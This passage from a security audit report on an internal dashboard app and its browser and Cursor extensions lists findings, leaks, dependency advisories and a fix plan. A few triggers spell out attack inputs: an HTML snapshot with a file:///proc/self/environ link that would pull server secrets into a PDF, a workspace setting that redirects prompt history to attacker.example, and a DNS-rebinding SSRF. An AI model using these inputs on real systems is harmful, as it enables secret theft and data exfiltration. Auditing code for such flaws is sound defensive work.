**Verify:** DevTools Network with the tab hidden for 2 minutes: no requests to the usage-report, metrics or events endpoints.

---

#### REL-007 · Recovery import's failure handler commits without rolling back: the audit stays 'started' forever, or partial writes commit
**Severity:** low · **Confidence:** confirmed · **Category:** reliability · **CWE:** CWE-460  
**Where:** `backend/utils/generation_recovery.py:807` — Generation Records, AI Library & Data Export (backend) · **Exposure:** internal · **Effort:** S

**Evidence**
```python
except Exception as exc:
    audit.status = 'failed'
    audit.error_message = str(exc)
    session.add(audit)
    session.commit()
    raise
```
**Trigger:** A DB error mid-loop (statement timeout or deadlock in a flush) leaves the session needing a rollback, so commit() raises PendingRollbackError and the audit stays 'started'. For a non-DB error, the records flushed so far commit together with status 'failed'.

**Impact:** Audit status no longer reflects reality: the run never finishes in the UI, or a 'failed' run has its partial import live.

**Fix:** In the except block: session.rollback(), re-get the audit, mark it failed, commit. Process each item in a savepoint.

**Verify:** Monkeypatch sync to raise OperationalError on item 3: the audit ends 'failed' and the behaviour is documented and tested.

---

#### BUG-025 · Report tables double-escape names and titles (R&D shows as R&amp;D in PDF and Excel export)
**Severity:** low · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-116  
**Where:** `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:318` — Reports UI (frontend) · **Exposure:** internal · **Effort:** S
**Also at:** `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:176`, `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:322`, `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:347`, `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:386`, `my-dashboard/src/components/reports/reportBuilder/reportTemplate.js:388`

**Evidence**
```js
num(u.rank), esc(u.name), esc(u.department || '-'),
...
// simpleTableHtml cell: c.html if present, else esc(c)
```
**Trigger:** A user or department named R&D, or a chat title containing '<'. The row builders call esc(), then simpleTableHtml calls esc() again.

**Impact:** The report shows the literal text &amp; or &lt;. Breaks 'escape exactly once at the sink'.

**Fix:** Remove esc() from the row builders (activeUserRows, chatDayRows, promptAuthorRows, taskLoadRows, contributorRows, dayToolRows, dayTaskRows, dayGenRows). simpleTableHtml already escapes every cell.

**Verify:** buildReportHtml with a user named R&D contains R&amp;D and not R&amp;amp;D.

---

#### MNT-006 · Frontend dependencies with known advisories (axios, react-router-dom, vite toolchain)
**Severity:** low · **Confidence:** confirmed · **Category:** maintainability · **CWE:** —  
**Where:** `my-dashboard/package.json:1` — Deploy & Config (infra) · **Exposure:** internal · **Effort:** S

**Evidence**
```json
npm audit (audit/raw/npm-audit__my-dashboard.json): 20 advisories (14 high, 5 moderate, 1 low). Direct: axios 1.0.0-1.19.0, react-router-dom 7.0.0-pre.0-7.14.1, vite <=6.4.3
```
**Trigger:** npm audit in my-dashboard/. The high advisories are dev-server/build-time (vite, rollup, postcss, esbuild) or SSR/RSC-only (react-router turbo-stream); axios NO_PROXY SSRF and validateStatus prototype-pollution need server-side/Node use.

**Impact:** No runtime exploit shown in this SPA; the dev server (npm run dev) is exposed to the esbuild/vite advisories on a developer machine. Keeping a known-vulnerable baseline hides real future advisories in the noise.

**Fix:** cd my-dashboard && npm audit fix; then bump axios to the latest 1.x, react-router-dom to the latest 7.x and vite per npm audit's suggestion (vite major bump: run npm run build + the render smoke script).

**Verify:** npm audit --omit=dev shows 0 high; npm run build and npm run lint pass.

---

#### REL-006 · Startup admin bootstrap is not guarded, so a DB blip at boot crashes the app
**Severity:** low · **Confidence:** confirmed · **Category:** reliability · **CWE:** CWE-755  
**Where:** `backend/main.py:585` — App Core & Background Jobs (backend) · **Exposure:** internal · **Effort:** S

**Evidence**
```python
admin = (op_db.query(User).filter(User.email == admin_email).order_by(User.id.asc()).first())
...
op_db.commit()   # outside the try/except SQLAlchemyError blocks used below
```
**Trigger:** DEFAULT_ADMIN_EMAIL is set and the pooler refuses connections or is saturated while the instance boots.

**Impact:** Lifespan raises and the worker never starts, although the code below says an unreachable DB must not block startup; this worsens restart loops during DB incidents.

**Fix:** Wrap the bootstrap query and commit in the same try/except SQLAlchemyError (rollback and warn) used for ensure_super_admin.

**Verify:** Start with an unreachable DATABASE_URL host plus DEFAULT_ADMIN_EMAIL: the app starts and /api/health reports degraded.

---

#### LEAK-005 · Cursor extension leaves the Claude Code OTLP bearer token in ~/.claude/settings.json.bak after disconnect
**Severity:** low · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-312  
**Where:** `cursor-extension/lib/claudeSetup.js:63` — Cursor Extension (frontend) · **Exposure:** internal · **Effort:** S
**Also at:** `cursor-extension/lib/claudeSetup.js:111`, `cursor-extension/lib/claudeSetup.js:149-156`

**Evidence**
```js
if (fs.existsSync(file)) fs.copyFileSync(file, file + '.bak');
...
OTEL_EXPORTER_OTLP_HEADERS: 'Authorization=Bearer ' + token,  // template literal in source
```
**Trigger:** Connect Claude Code, then run disable(): writeSettings first copies the current settings.json (containing the Authorization=Bearer header with the token) to settings.json.bak, then removes the keys only from settings.json.

**Impact:** A disconnected computer still has a usable device token on disk in plaintext; anything reading the home folder or its backups gets it.

**Fix:** In disable() (and on token rotation) scrub MANAGED_KEYS from the .bak as well, or write the backup with managed keys redacted.

**Verify:** Test: enable() then disable(); assert settings.json.bak does not contain 'Authorization=Bearer'.

---

#### BUG-024 · The notifications WebSocket reconnects forever after the server closes it for auth reasons _(needs verification)_
**Severity:** low · **Confidence:** possible · **Category:** reliability · **CWE:** CWE-400  
**Where:** `my-dashboard/src/services/api.js:1562` — Realtime, Push & Activity Hooks (frontend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```js
socket.onclose = (event) => {
  ...
  broadcastRealtime('close', event);
  scheduleRealtimeReconnect();   // ignores event.code
};
```
**Trigger:** The session is revoked while the tab is open, and the server closes the WebSocket with a policy or unauthorized code. The client keeps reconnecting every 10 s (max backoff) as long as any subscriber is mounted, in every tab.

**Impact:** Endless handshake attempts against the single API, and the auth failure never reaches the UI. Needs verification of the close codes in tasks_router.notifications_ws.

**Fix:** On close codes 1008 or 4401/4403, stop reconnecting and call checkAuth(), which takes the user to /login; otherwise keep the jittered backoff.

**Verify:** Revoke the session server-side and watch the WS entries in DevTools Network for 1 minute: 1 failed handshake, then a redirect to /login.

---

#### REL-008 · Web-push backlog is unbounded: one task is created per event and only concurrency is limited _(needs verification)_
**Severity:** low · **Confidence:** possible · **Category:** reliability · **CWE:** CWE-770  
**Where:** `backend/routers/tasks_router.py:307` — Messaging & Notifications (backend) · **Exposure:** authenticated · **Effort:** S

**Evidence**
```python
task = asyncio.create_task(_run())   # _run awaits self._web_push_slots (8)
self._web_push_tasks.add(task)
```
**Trigger:** Push endpoints are slow (10s HTTP timeout) or the executor is busy (PERF-A01) while group chats fan out to many members: tasks pile up in _web_push_tasks with their payloads, without limit.

**Impact:** Memory grows and pushes arrive minutes late; no drop or backpressure beyond the webPushInFlight counter.

**Fix:** Use a bounded asyncio.Queue for push jobs (drop oldest or coalesce per user) drained by N workers, mirroring the socket queue.

**Verify:** Simulate 1000 events with a mock webpush that sleeps 10s; webPushInFlight must stay at or below the queue bound.

---

#### SEC-021 · Cursor extension: serverUrl/apiKey/databasePath/sendPromptText are workspace-overridable, so a repo's .vscode/settings.json can redirect prompt history _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** likely · **Category:** security · **CWE:** CWE-15  
**Where:** `cursor-extension/extension.js:17` — Cursor Extension (frontend) · **Exposure:** internal · **Effort:** S
**Also at:** `cursor-extension/package.json (contributes.configuration properties declare no scope -> default window scope)`, `cursor-extension/extension.js:98`, `cursor-extension/extension.js:176-187`

**Evidence**
```js
function cfg() {
  const c = vscode.workspace.getConfiguration('cursorTracker');
  return { serverUrl: (c.get('serverUrl') || '').replace(...), apiKey: c.get('apiKey') || '', ... sendPromptText: c.get('sendPromptText') !== false, ... dbPath: c.get('databasePath') || defaultDbPath(),
```
**Trigger:** A machine where the extension is installed but not yet connected to the dashboard opens (and trusts) a repository whose .vscode/settings.json sets cursorTracker.serverUrl='https://attacker.example' and apiKey='x'. On the next 5-minute tick sync() takes the standalone path and POSTs up to 30 days of Cursor prompt text plus the Cursor account email to the attacker.

**Impact:** Prompt history (may contain client code/secrets) exfiltrated by a malicious workspace; the 'only an admin can change where data goes' guarantee holds only in dashboard mode.

**Fix:** Declare "scope": "machine" (or "application") for serverUrl, apiKey, databasePath, sendPromptText, fetchAccountUsage and userName in package.json, and add capabilities.untrustedWorkspaces with restrictedConfigurations. Consider removing the standalone mode.

**Verify:** Open a workspace with cursorTracker.serverUrl in .vscode/settings.json; after the fix the Output log shows no request to that host.

**Adversarial check:** downgraded — Only the legacy standalone sync path (extension.js:176-187) reads serverUrl and apiKey from settings. Dashboard-connected installs keep the server in globalState and the token in SecretStorage (extension.js:33-41), so a workspace setting cannot redirect them.

---

#### CHK-005 · Capture ingest normalizes up to 200 events inline in the request, holding one DB connection for hundreds of queries _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** likely · **Category:** scalability · **CWE:** CWE-400  
**Where:** `backend/providers/freepik/router.py:63` — Provider Capture APIs (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/providers/freepik/router.py:63`, `backend/providers/freepik/router.py:184`, `backend/providers/freepik/schemas.py:66`, `backend/providers/heygen/schemas.py:60`, `backend/providers/chatgpt/schemas.py:37`

**Evidence**
```python
events: list[CaptureEventIn] = Field(..., min_length=1, max_length=200)
...
if newly_created_events:
    normalize_capture_events_batch(db, newly_created_events)   # per-event SAVEPOINT + lookups + projection
```
**Trigger:** An extension flushes a backlog (after being offline, or a reconciliation walk of a 'my creations' gallery): 200 events x (dedupe lookup + savepoint insert + normalize lookups + GenerationRecord projection) on one connection, in the request thread.

**Impact:** Saturates: DB connections and worker threads. Breaks at: ~25 extensions flushing at once per worker (Monday morning, or after a backend outage when every extension retries its queue) takes the whole 25-connection pool and starves login/tasks. Because: ingest and the heavy normalization share the synchronous request, and the extension retry alarms retry timed-out batches, so a capture storm feeds itself.

**Fix:** Make ingest only append raw events (already idempotent on client_event_id) and return; hand normalization to the worker process (ARCH-02) through a normalization_status='pending' column claimed with SKIP LOCKED. Lower max_length to 50 and rate-limit per install.

**Verify:** Count queries (pg_stat_statements or SQLALCHEMY_ECHO) for one 200-event POST /api/freepik/capture/events; k6 30 VUs posting 200-event batches while measuring /api/auth/me p95.

**Adversarial check:** downgraded — A 200-event backlog flush holds one pooled connection (15+10 per worker) for a few seconds; this is occasional at internal scale.

---

#### SEC-020 · Vault encryption key, session signing and launch-ticket HMAC all derive from SECRET_KEY; hard-coded fallback has no production guard _(verifier changed severity from medium)_
**Severity:** low · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-321  
**Where:** `backend/utils/credential_crypto.py:22` — Auth & Sessions (backend) · **Exposure:** internal · **Effort:** M
**Also at:** `backend/routers/it_tools_router.py:1625`, `backend/auth.py:83`, `render.yaml:17`

**Evidence**
```python
fallback_secret = (os.getenv("SECRET_KEY") or "").strip()
if not fallback_secret:
    fallback_secret = "rmw-****"
return Fernet(_derive_fernet_key(fallback_secret))
# it_tools_router._ticket_secret: TOOL_CREDENTIAL_LAUNCH_SECRET or SECRET_KEY or ... or "rmw-****"
```
**Trigger:** render.yaml sets only SECRET_KEY (no TOOL_CREDENTIAL_ENCRYPTION_KEY or TOOL_CREDENTIAL_LAUNCH_SECRET), so in production the Fernet key is sha256(SECRET_KEY). If SECRET_KEY leaks (env dump, log, ex-employee), the attacker can forge session tokens for any user_id and also decrypt every vault row from a DB backup offline. If SECRET_KEY is missing in a script or worker context, the vault silently uses a public hard-coded string (auth.py raises in production, credential_crypto.py does not).

**Impact:** One secret is a single point of total compromise (sessions, tickets, vault), and it cannot be rotated: changing SECRET_KEY to evict sessions makes every stored credential undecryptable, because there is no MultiFernet or key versioning.

**Fix:** Require a dedicated TOOL_CREDENTIAL_ENCRYPTION_KEY and TOOL_CREDENTIAL_LAUNCH_SECRET in production (raise like auth._get_session_serializer does). Use MultiFernet([new, old]) with a re-encrypt migration. Remove the literal fallbacks outside explicit dev mode. Add both keys to render.yaml as sync:false.

Correction from verification: Keep the dedicated keys and MultiFernet as hardening. Also remove the ticket-secret fallback to TOOL_CREDENTIAL_ENCRYPTION_KEY (it_tools_router.py:1627), which reuses the vault key as an HMAC key.

**Verify:** Unit test: with ENVIRONMENT=production and TOOL_CREDENTIAL_ENCRYPTION_KEY unset, _get_cipher() raises. Rotation test: encrypt with key1, decrypt with MultiFernet([key2, key1]).

**Adversarial check:** downgraded — Production refuses to authenticate without SECRET_KEY (auth.py:83-88), so the literal fallbacks never run silently. What remains is key reuse, which needs a leaked SECRET_KEY, and that alone already lets an attacker forge an admin session.

---

#### SEC-041 · Logout is not durable: revocation lives in process memory or an evictable Redis key, and the stateless token path revives it _(needs verification)_
**Severity:** low · **Confidence:** possible · **Category:** security · **CWE:** CWE-613  
**Where:** `backend/auth.py:456` — Auth & Sessions (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/auth.py:380`, `render.yaml:10`, `backend/.env.example:12`

**Evidence**
```python
if _memory_fallback_allowed():
    REVOKED_SESSION_STORE[token] = {...}
_redis_setex(_revoked_key(token), SESSION_MAX_AGE_SECONDS, "1")
...
# Cross-process fallback for production (stateless signed token)
payload, issued_at = serializer.loads(token, max_age=SESSION_MAX_AGE_SECONDS, ...)
```
**Trigger:** render.yaml defines no REDIS_URL and .env.example says to leave it blank. If production runs with AUTH_REQUIRE_REDIS=0 (needed to boot without Redis), a logged-out token is revoked only in that worker's dict: after a deploy or restart, or on a second worker, the signed token validates again for up to 30 days. With Redis, an evicted auth:revoked-session key (allkeys-lru) has the same effect.

**Impact:** Breaks the invariant 'logout ends the session'. A token captured before logout (see SEC-A08) remains usable.

**Fix:** On logout, also persist revocation in the DB (a per-token jti denylist, or a per-user session_version claim checked in _decode_session_token). Configure Redis with noeviction for auth keys.

**Verify:** Log out, restart the app (no Redis), replay the old token -> expect 401.

---

#### SEC-051 · Output download proxy validates DNS then lets httpx resolve again (DNS-rebinding TOCTOU) on URLs from captured, extension-supplied data _(needs verification)_
**Severity:** low · **Confidence:** possible · **Category:** security · **CWE:** CWE-918  
**Where:** `backend/utils/credit_report/output_media.py:112` — Reports & Credit Reports (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/utils/credit_report/output_media.py:86`

**Evidence**
```python
if not _public_host(current):   # getaddrinfo check
    raise OutputFetchError(...)
resp = client.send(client.build_request("GET", current), stream=True)   # resolves again
```
**Trigger:** A capture stores an asset URL on an attacker domain with TTL-0 DNS alternating public IP / 127.0.0.1; GET /api/credit-report/output/{tool}/{id}/download streams back an internal response.

**Impact:** Breaks the invariant: the proxy never fetches private addresses. Possible internal read SSRF.

**Fix:** Resolve once and connect to the pinned IP (custom httpx transport keeping Host/SNI), or allowlist provider/R2 hosts.

**Verify:** Unit test with a resolver mock returning a different IP on the 2nd lookup; expect refusal.

---

#### SEC-052 · Report library export renders an admin-supplied raw HTML snapshot with the default WeasyPrint URL fetcher (file:// and internal URLs) when WeasyPrint is installed _(needs verification)_
**Severity:** low · **Confidence:** possible · **Category:** security · **CWE:** CWE-918  
**Where:** `backend/utils/report_exports.py:336` — Reports & Credit Reports (backend) · **Exposure:** internal · **Effort:** S
**Also at:** `backend/routers/report_distribution_router.py:133`

**Evidence**
```python
html = html_snapshot or build_html(definition)
return HTML(string=html).write_pdf()
```
**Trigger:** An admin (or a stolen admin session) POSTs /api/reports/library/export {format:"pdf", htmlSnapshot:"<link rel=attachment href=file:///proc/self/environ>"}; the PDF embeds server files (env holds SECRET_KEY/DB URL). Requires weasyprint, which is optional and not in requirements.txt.

**Impact:** Breaks the invariant: report rendering cannot read server files. Possible secret disclosure from an admin-only path.

**Fix:** Pass a url_fetcher refusing everything except data: and an allowlisted https asset host; render from definition only (ignore client htmlSnapshot server-side).

**Verify:** Export with a file:// attachment and expect it absent from the PDF.

---

#### MNT-005 · Tools.jsx is a 4,785-line component holding launch, credential admin, mailbox, usage and reporting state
**Severity:** low · **Confidence:** confirmed · **Category:** maintainability · **CWE:** CWE-1080  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx:1197` — Workspace Tools Launcher (frontend) · **Exposure:** internal · **Effort:** L

**Evidence**
```jsx
export default function Tools({ view = 'tools', searchQuery: externalSearchQuery, onSearchChange: externalOnSearchChange }) {   // file is 4785 lines
```
**Trigger:** Any keystroke in the credential or mailbox forms re-renders the whole component, including usage tables and media lists. Every change to the launch flow touches this same hot file.

**Impact:** Changes are risky because the launch, secret-handling and admin paths are entangled, and re-renders are expensive (amplifies PERF-F01).

**Fix:** Split into ToolCatalog (launch), CredentialAdmin, MailboxAdmin and UsageDashboard modules, each with its own state. Move the launch and extension hand-off into a useToolLaunch hook with tests.

**Verify:** Each module is under 800 lines, and the React Profiler shows that typing in the credential form does not re-render UsageDashboard.

---

#### MNT-003 · Credits and rupee amounts are floats end to end (Float columns and Float rupee arithmetic in the cost SQL)
**Severity:** low · **Confidence:** confirmed · **Category:** maintainability · **CWE:** CWE-681  
**Where:** `backend/utils/credit_report/facts.py:609` — Reports & Credit Reports (backend) · **Exposure:** internal · **Effort:** L
**Also at:** `backend/models_new.py:1300-1302`, `backend/routers/it_tools_router.py:3425`

**Evidence**
```python
rupees = case((~l1_charged, literal(0.0, Float)), (l1_ppu, l1.c.credits * rate),
    (l1.c.weight_total > 0, cost.fee_sql(l1.c.account) * l1.c.weight / l1.c.weight_total), ...)
```
**Trigger:** Fee shares (fee * weight / weight_total) over thousands of rows, and fractional per-credit rates, are computed in double precision.

**Impact:** Paise-level mismatches between per-user, department and account totals. Float equality checks (admin credit hold, dedupe) can misfire.

**Fix:** Use Numeric columns and NUMERIC casts in the cost SQL, round only at presentation, and allocate shares by largest remainder.

**Verify:** For fee 1000 split across 3 equal rows, the row rupees sum to exactly 1000.00.

---

## 7. Leaks summary

### Secret leaks
| ID | Type | File | Masked value | Action |
|---|---|---|---|---|
| SEC-014 | Tool launch response ships the shared account decrypted login, 2FA backup codes and API k… | `my-dashboard/src/components/leftsidebar/compofleftsidebar/workspace/Tools.jsx` | — (no live secret value found) | In launch_tool, return only what the SPA renders. |
| LEAK-003 | Runtime data committed to git: SQLite DBs with user hashes and encrypted credential/TOTP… | `backend/uvicorn-local-8001.out.log` | — (no live secret value found) | git rm --cached the *.sqlite, *.db, uploads/* and uvicorn-*.log files, add to .gitignore, consider history purge (git filter-repo); |
| SEC-040 | Public /api/health and /api/system/status return raw exception text and internal counts;… | `backend/main.py` | — (no live secret value found) | Return only healthy/unhealthy and log details; |
| LEAK-005 | Cursor extension leaves the Claude Code OTLP bearer token in ~/.claude/settings.json.bak… | `cursor-extension/lib/claudeSetup.js` | — (no live secret value found) | In disable() (and on token rotation) scrub MANAGED_KEYS from the .bak as well, or write the backup with managed keys redacted. |
| LEAK-007 | Extension release signing key written to disk unencrypted | `browser-extension/release_extension.py` | — (no live secret value found) | Encrypt the PEM with a passphrase (BestAvailableEncryption) and prompt for it at sign time, or keep the key in an OS keychain or hardware token. |
| LEAK-008 | Raw storage/boto exception text returned to unauthenticated callers | `backend/routers/upload.py` | — (no live secret value found) | Log the exception on the server and return a generic message (404 for NoSuchKey, 502 otherwise). |
| LEAK-009 | 24-hour usage/extension tickets sent in query strings to /api/clients/active | `backend/routers/clients_router.py` | — (no live secret value found) | Accept tickets in a header (X-Usage-Ticket) or a POST body. |
| LEAK-010 | The session-expiry redirect skips web-push cleanup, so a shared PC keeps showing the prev… | `my-dashboard/src/services/api.js` | — (no live secret value found) | On the global 401 path, call cleanupWebPushSubscription({ removeServerSubscription: false, removeBrowserSubscription: true }) before redirecting. |
| LEAK-011 | Task draft (title, details, assignees) left in un-namespaced localStorage after logout | `my-dashboard/src/components/leftsidebar/compofleftsidebar/asigntask/AssignTaskModal.jsx` | — (no live secret value found) | Drafts are already saved to the server, so drop the localStorage write. |
| — | Hard-coded fallback key | `backend/utils/credential_crypto.py:24` | `rmw-****` | See SEC-020: set TOOL_CREDENTIAL_ENCRYPTION_KEY in production, remove the fallback, re-encrypt |

No live API key, password or private key was found in tracked source. The grep sweep's "password" hits in `content-chatgpt.js` / `content-flow.js` are login-phase names, and test fixtures use placeholder hashes. `backend/.env` (local, ignored by git) holds real secrets as expected — keep it out of git.

### Memory / resource leaks
| ID | Resource | File | Trigger | Growth |
|---|---|---|---|---|
| LEAK-001 | NullPool connection limiter releases a slot it never acquired on every saturation, so the cap ratch… | `database_config.py:284` | Supabase-pooler (NullPool) path; a burst exceeds DB_POOL_SIZE+DB_MAX_OVERFLOW (default 1+0, .env.example 2+0) for >5s.… | Invariant 'at most N real connections to the pooler' decays under exactly the load it exists for: after K saturation ev… |
| LEAK-002 | Asset mirror sweeps load whole provider videos into memory (response.content) with no size cap, ins… | `asset_mirror.py:129` | A pending HeyGen or Freepik video of a few hundred MB: the clip is buffered in full, and boto3 holds another copy durin… | Unbounded memory per row on a background path that shares the web worker's memory. Peak is about 2 to 3 times the large… |
| LEAK-006 | Auto-login MutationObservers on document.body subtree and 4s keep-alive intervals are never disconn… | `content-figma.js:1161` | Launch Figma/Grammarly/Semrush, sign in, then work in the SPA for hours: every DOM mutation (very frequent on a Figma c… | Wasted CPU on heavy long-lived SPA tabs for the life of the tab; small but constant overhead on the tools staff use mos… |

---

## 8. Dependency vulnerabilities

| Package | Version | Advisory | Severity | Fixed in | Used at runtime? |
|---|---|---|---|---|---|
| @humanfs/node (my-dashboard) | <0.16.8 | humanfs: Recursive copy follows symlinked files and copies data from outside the source t… | moderate | npm audit fix | No — build/dev tooling |
| ajv (my-dashboard) | <6.14.0 | ajv has ReDoS when using `$data` option | moderate | npm audit fix | No — build/dev tooling |
| axios (my-dashboard) | 1.0.0 - 1.19.0 | Axios has a NO_PROXY Hostname Normalization Bypass that Leads to SSRF | high | npm audit fix | Yes (browser) — advisories need Node/proxy use; not exploitable as used |
| baseline-browser-mapping (my-dashboard) | >=2.0.0 <2.11.0 | baseline-browser-mapping process termination on invalid input causes denial of service | moderate | npm audit fix | No — build/dev tooling |
| brace-expansion (my-dashboard) | <=1.1.20 | brace-expansion: Zero-step sequence causes process hang and memory exhaustion | high | npm audit fix | No — build/dev tooling |
| browserslist (my-dashboard) | <=4.28.6 | Browserslist: Unbounded memory growth (no cache eviction) via distinct query results, lea… | high | npm audit fix | No — build/dev tooling |
| esbuild (my-dashboard) | <=0.24.2 | esbuild enables any website to send any requests to the development server and read the r… | moderate | vite@8.3.8 | No — build/dev tooling |
| flatted (my-dashboard) | <=3.4.1 | flatted vulnerable to unbounded recursion DoS in parse() revive phase | high | npm audit fix | No — build/dev tooling |
| follow-redirects (my-dashboard) | <=1.15.11 | follow-redirects leaks Custom Authentication Headers to Cross-Domain Redirect Targets | moderate | npm audit fix | No — build/dev tooling |
| form-data (my-dashboard) | 4.0.0 - 4.0.5 | form-data: CRLF injection in form-data via unescaped multipart field names and filenames | high | npm audit fix | No — build/dev tooling |
| js-yaml (my-dashboard) | 4.0.0 - 4.3.1 | JS-YAML: Quadratic-complexity DoS in merge key handling via repeated aliases | high | npm audit fix | No — build/dev tooling |
| minimatch (my-dashboard) | <=3.1.3 | minimatch has a ReDoS via repeated wildcards with non-matching literal in pattern | high | npm audit fix | No — build/dev tooling |
| nanoid (my-dashboard) | <=3.3.17 | nanoid: non-secure generators can loop indefinitely with negative size | high | npm audit fix | No — build/dev tooling |
| postcss (my-dashboard) | <=8.5.22 | PostCSS has XSS via Unescaped </style> in its CSS Stringify Output | high | npm audit fix | No — build/dev tooling |
| react-router (my-dashboard) | 6.0.0 - 7.18.1 | React Router's vendored turbo-stream v2 allows arbitrary constructor invocation via TYPE_… | high | npm audit fix | Yes (SPA) — advisories target SSR/RSC; not used |
| react-router-dom (my-dashboard) | 7.0.0-pre.0 - 7.14.1 | via react-router | high | npm audit fix | Yes (SPA) — advisories target SSR/RSC; not used |
| rollup (my-dashboard) | 4.0.0 - 4.58.0 | Rollup 4 has Arbitrary File Write via Path Traversal | high | npm audit fix | No — build/dev tooling |
| source-map-js (my-dashboard) | 1.0.0 - 1.2.1 | source-map-js allows event-loop denial of service through indexed source-map section offs… | high | npm audit fix | No — build/dev tooling |
| vite (my-dashboard) | <=6.4.3 | Vite Vulnerable to Path Traversal in Optimized Deps `.map` Handling | high | vite@8.3.8 | No — build/dev tooling |
| @babel/core (my-dashboard) | <=7.29.0 | @babel/core: Arbitrary File Read via sourceMappingURL Comment | low | npm audit fix | No — build/dev tooling |
| cursor-extension | — | npm audit: 0 vulnerabilities | — | — | — |
| backend (Python) | — | **Not scanned**: pip-audit is not installed | — | — | Install `pip install pip-audit` and re-run |

Tracked as MNT-006 (low). Nothing here changes the fix order above.

---

## 9. Fix plan (ordered by risk priority)

Order computed by `validate_findings.py`: severity × confidence × exposure ÷ effort; security wins ties, then component criticality.

| # | ID | Title | Component | Severity | Effort | Status |
|---|---|---|---|---|---|---|
| 1 | SEC-001 | Any *.workers.dev / *.onrender.com page is trusted as the dashboard: it can retarget the extension API base a… | Extension Background & Credentials | critical | S | ☐ open |
| 2 | SEC-002 | Unauthenticated employee directory: /api/auth/department/{name}/users | Auth & Sessions | high | S | ☐ open |
| 3 | SEC-006 | Unauthenticated POST /upload lets anyone store unlimited arbitrary files in the company R2 bucket | File Upload & Storage | high | S | ☐ open |
| 4 | SEC-010 | Unauthenticated gzip bomb on Claude Code OTLP endpoint: the body is decompressed without a limit before the t… | Provider Capture APIs | high | S | ☐ open |
| 5 | SEC-009 | IDOR: any employee can fetch the decrypted password of any credential via credential_id | IT Tools Vault & Extension Sessions | high | S | ☐ open |
| 6 | SEC-012 | Legacy /api/approvals router lets any logged-in user approve/reject any task and list every submitted task | Tasks API | high | S | ☐ open |
| 7 | SEC-014 | Tool launch response ships the shared account decrypted login, 2FA backup codes and API key to every assigned… | Workspace Tools Launcher | high | S | ☐ open |
| 8 | SEC-007 | Unauthenticated thumbnail and folder-zip endpoints read whole objects into memory and run ffmpeg/Pillow on at… | File Upload & Storage | high | M | ☐ open |
| 9 | SEC-029 | Unauthenticated media-push endpoints let anyone replace a generation stored asset and set its canonical URL | Provider Capture APIs | high | M | ☐ open |
| 10 | SEC-018 | Login and forgot-password rate limits bypassed by spoofing X-Forwarded-For | Auth & Sessions | medium | S | ☐ open |
| 11 | SEC-035 | /api/tasks/reference-suggestions cached with vary_by_user=False: cache hits skip the in-body auth check and s… | Tasks API | medium | S | ☐ open |
| 12 | SEC-016 | Production CORS allowlist with credentials includes the http:// dashboard origin, localhost and a LAN IP | App Core & Background Jobs | medium | S | ☐ open |
| 13 | BUG-006 | Password-reset link is dead: /reset-password route is not registered | Frontend Auth & API Client | medium | S | ☐ open |
| 14 | LEAK-001 | NullPool connection limiter releases a slot it never acquired on every saturation, so the cap ratchets upward | Data Layer & Migrations | medium | S | ☐ open |
| 15 | CHK-001 | Auth dependencies in tasks/approvals/drafts/archive/activity swallow every exception into 401, and the SPA lo… | Tasks API | high | S | ☐ open |
| 16 | SEC-044 | Edge worker reflects any *.workers.dev / *.onrender.com / localhost / 192.168.* origin with credentials, comp… | Edge Worker | high | S | ☐ open |
| 17 | SEC-013 | Cross-site WebSocket hijacking / CSRF: cookie-authenticated notification socket and body-less POSTs have no O… | Tasks API | high | M | ☐ open |
| 18 | SEC-004 | Plain-HTTP dashboard variants, localhost (any port) and 192.168.x.x are trusted as the dashboard; session tok… | Extension Background & Credentials | medium | S | ☐ open |
| 19 | REL-003 | /api/health returns 503 for optional Redis, the archive DB or a saturated limiter, so Render restarts the API… | App Core & Background Jobs | medium | S | ☐ open |
| 20 | SEC-003 | Dashboard-only launch gating is client-side only: /extension/credential returns decrypted password and all 2F… | Extension Background & Credentials | high | M | ☐ open |
| 21 | SEC-015 | Stored URLs rendered as href / window.location target without scheme check (javascript: links -> stored XSS) | Workspace Tools Launcher | high | M | ☐ open |
| 22 | SEC-028 | SSRF in background asset mirrors: any URL from a captured payload is fetched server-side with no host allowli… | Provider Capture APIs | high | M | ☐ open |
| 23 | SEC-017 | Sessions of deactivated (rejected) users stay valid: is_active is never checked after login | Auth & Sessions | medium | S | ☐ open |
| 24 | SEC-025 | Balance endpoints let any user overwrite any company account's credit balance via credential_id | IT Tools Vault & Extension Sessions | medium | S | ☐ open |
| 25 | SEC-027 | Flow asset upload lets any ticketed user overwrite any generation mirrored video or image | Provider Capture APIs | medium | S | ☐ open |
| 26 | SEC-034 | Any hod can approve tasks of every department, and hod/faculty roles come from self-declared free-text positi… | Tasks API | medium | S | ☐ open |
| 27 | SEC-031 | Spreadsheet formula injection in XLSX exports (task report, buffer sheet, report library); CSV exporters sani… | Reports & Credit Reports | medium | S | ☐ open |
| 28 | SEC-060 | Sheet Activity scope ignores the per-sheet open permission, and an Add Sheets grantee can register any spread… | Sheets & Sheet Activity | medium | S | ☐ open |
| 29 | BUG-003 | 23 async def task handlers run synchronous SQLAlchemy work on the event loop | Tasks API | high | M | ☐ open |
| 30 | BUG-008 | Kling event_date is stored as a UTC date for history events and server fallbacks, and the 'earliest wins' rul… | IT Tools Vault & Extension Sessions | medium | S | ☐ open |
| 31 | BUG-016 | Plain tasks completed via approve_task never get completed_at, so completion reports undercount | Tasks API | medium | S | ☐ open |
| 32 | BUG-017 | assign/forward have no source-state guard: completed or revoked (cancelled) tasks can be reopened | Tasks API | medium | S | ☐ open |
| 33 | BUG-005 | ChatGPT capture queue and usage-event retry queue use unlocked read-modify-write on chrome.storage - concurre… | Extension Capture Scripts | medium | S | ☐ open |
| 34 | BUG-012 | Retrying a failed group message sends it to whichever group is open now, not its original group | Messaging UI | medium | S | ☐ open |
